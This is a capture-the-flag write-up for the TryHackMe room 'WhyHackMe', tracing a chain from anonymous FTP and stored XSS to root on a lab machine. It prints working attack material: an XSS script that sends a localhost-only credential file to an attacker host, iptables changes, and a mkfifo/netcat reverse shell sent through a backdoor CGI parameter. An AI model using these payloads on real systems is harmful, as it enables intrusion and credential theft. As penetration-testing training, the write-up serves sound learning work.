# TryHackMe - WhyHackMe

* **Platform:** TryHackMe
* **Room:** WhyHackMe
* **Difficulty:** Medium
* **Tools Used:** Nmap, FTP, Gobuster, Burp Suite, cURL, Python, Wireshark, Netcat, SSH

## TL;DR Summary

```text
Port Enumeration
        ↓
Anonymous FTP Note
        ↓
Stored XSS
        ↓
Localhost Credential Theft
        ↓
SSH as jack
        ↓
HTTPS Backdoor Discovery
        ↓
PCAP TLS Decryption
        ↓
Command Execution as www-data
        ↓
Sudo to Root
```

## Enumeration

I started with a full TCP scan.

```bash
export ip=10.10.10.10
nmap -Pn -sC -sV -p- $ip

PORT      STATE    SERVICE VERSION
21/tcp    open     ftp     vsftpd 3.0.3
22/tcp    open     ssh     OpenSSH 8.2p1
80/tcp    open     http    Apache httpd 2.4.41
41312/tcp filtered unknown
```

The FTP service allowed anonymous access.

```bash
ftp $ip

Name: anonymous
Password:
230 Login successful.

ftp> ls
-rw-r--r-- 1 0 0 318 update.txt

ftp> get update.txt
226 Transfer complete

cat update.txt
Hey, I removed the old user mike.
For the new account, visit 127.0.0.1/dir/pass.txt.
This file is only accessible from localhost.
- admin
```

The note revealed an internal credential file at `/dir/pass.txt`. Direct access from my machine was forbidden.

```bash
curl -i http://$ip/dir/pass.txt

HTTP/1.1 403 Forbidden
```

I enumerated the HTTP application.

```bash
gobuster dir -u http://$ip -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-small.txt -x php

/index.php       (Status: 200)
/blog.php        (Status: 200)
/login.php       (Status: 200)
/register.php    (Status: 200)
/dir             (Status: 403)
/assets          (Status: 301)
/config.php      (Status: 200)
```

## Analysis

### Stored XSS

The blog page contained comments monitored by the administrator. I registered a normal account and tested the input fields.

A script in the comment body was HTML encoded, but the username field was rendered without proper output encoding.

```bash
curl -s -X POST http://$ip/register.php -d 'username=<script>alert("XSS")</script>&password=********************************'

Registration successful

curl -s -X POST http://$ip/blog.php -d 'comment=Test comment'

Comment posted
```

The stored script executed in the administrator’s browser. This is a client-side stored XSS finding rather than proof of a server-side request forgery vulnerability.

### Credential Exposure

I created an external JavaScript file that requests `127.0.0.1/dir/pass.txt`, Base64-encodes the response, and forwards it to my listener.

```bash
cat > xss.js <<'JS'
var target = "http://127.0.0.1/dir/pass.txt";
var receiver = "http://10.10.10.20/data";
var xhr = new XMLHttpRequest();

xhr.onreadystatechange = function () {
    if (xhr.readyState === XMLHttpRequest.DONE) {
        fetch(receiver + "?" + encodeURIComponent(btoa(xhr.responseText)));
    }
};

xhr.open("GET", target, true);
xhr.send();
JS

python3 -m http.server 80

Serving HTTP on 0.0.0.0 port 80
10.10.10.10 - - "GET /data?******************************** HTTP/1.1" 404 -
```

I registered a new account with a username that loaded the JavaScript file.

```bash
curl -s -X POST http://$ip/register.php -d 'username=<script src="http://10.10.10.20/xss.js"></script>&password=********************************'

Registration successful
```

The administrator opened the page and fetched the internal file. I decoded the returned value.

```bash
echo '********************************' | base64 -d

jack:********************************
```

## Exploitation

### SSH as jack

I used the recovered credentials to connect over SSH.

```bash
ssh jack@$ip

jack@ubuntu:~$ whoami
jack

jack@ubuntu:~$ cat user.txt
********************************
```

I inspected the files in `/opt`.

```bash
ls -la /opt

-rw-r--r-- 1 root root 1,024 urgent.txt
-rw-r--r-- 1 root root 4,096 capture.pcap

cat /opt/urgent.txt
Attackers placed files in /usr/lib/cgi-bin/.
The HTTPS backdoor is blocked with an iptables rule.
Review capture.pcap and clean up the server.
```

The note indicated that the filtered port 41312 hosted an HTTPS backdoor. I checked the web configuration and found the certificate key location.

```bash
grep -R "Listen 41312\|SSLCertificateKeyFile\|ScriptAlias" /etc/apache2/sites-enabled /etc/apache2/ports.conf

Listen 41312
SSLCertificateKeyFile /etc/apache2/certs/apache.key
ScriptAlias /cgi-bin/ /usr/lib/cgi-bin/
```

## Privilege Escalation

### Opening the HTTPS Service

I checked the current firewall rules.

```bash
sudo -l

User jack may run the following commands on ubuntu:
    (ALL) NOPASSWD: /usr/sbin/iptables

sudo /usr/sbin/iptables -L --line-numbers

1  DROP  tcp  --  anywhere  anywhere  tcp dpt:41312
```

I replaced the blocking rule with an allow rule.

```bash
sudo /usr/sbin/iptables -R INPUT 1 -p tcp -m tcp --dport 41312 -j ACCEPT
sudo /usr/sbin/iptables -L --line-numbers

1  ACCEPT  tcp  --  anywhere  anywhere  tcp dpt:41312
```

The HTTPS service was now reachable.

### Decrypting the PCAP

I opened the saved packet capture in Wireshark and identified encrypted TLS traffic. The notes document successful decryption in this particular lab. Possession of a server private key does not generally decrypt every TLS session, particularly when forward secrecy is used.

```bash
ls -l /etc/apache2/certs/apache.key
-rw-r--r-- 1 jack jack 1,700 /etc/apache2/certs/apache.key

cp /etc/apache2/certs/apache.key /tmp/apache.key
```

After importing the key in Wireshark, the decrypted HTTP requests revealed the backdoor endpoint and its parameters:

```bash
/cgi-bin/5UP3r53Cr37.py
key=********************************
iv=********************************
cmd=<command>
```

### Command Execution

I tested the command parameter through the newly opened HTTPS port.

```bash
curl -k -s "https://$ip:41312/cgi-bin/5UP3r53Cr37.py?key=********************************&iv=********************************&cmd=id"

uid=33(www-data) gid=1003(h4ck3d) groups=1003(h4ck3d)
```

The backdoor executed commands as `www-data`. I started a listener and sent a reverse shell through the `cmd` parameter.

```bash
nc -lvnp 443

listening on [any] 443 ...
```

```bash
curl -k -s "https://$ip:41312/cgi-bin/5UP3r53Cr37.py?key=********************************&iv=********************************" --data-urlencode 'cmd=rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc 10.10.10.20 443 >/tmp/f'

Connection received
www-data@ubuntu:/usr/lib/cgi-bin$ whoami
www-data
```

I stabilized the shell.

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
www-data@ubuntu:/usr/lib/cgi-bin$ id
uid=33(www-data) gid=1003(h4ck3d) groups=1003(h4ck3d)
```

### Sudo to Root

I checked the sudo configuration for `www-data`.

```bash
sudo -l

User www-data may run the following commands on ubuntu:
    (ALL : ALL) NOPASSWD: ALL
```

The account had unrestricted sudo access, so I switched to root.

```bash
sudo su -

root@ubuntu:~# whoami
root

root@ubuntu:~# cat /root/root.txt
********************************
```

## What We Learned

* Anonymous FTP access can expose internal notes and sensitive paths.
* Stored XSS in a username field can be used to make an administrator's browser access localhost-only resources.
* Internal-only files may still be reachable through a trusted browser context.
* Filtered ports should be investigated from the target host and through firewall rules.
* TLS decryption depends on the protocol, key exchange and available session secrets; a server private key alone is not generally sufficient.
* Packet captures can reveal hidden endpoints and command parameters after decryption.
* CGI scripts that execute user-controlled commands lead to remote code execution.
* Sudo rules granting unrestricted access to service accounts provide immediate root access.
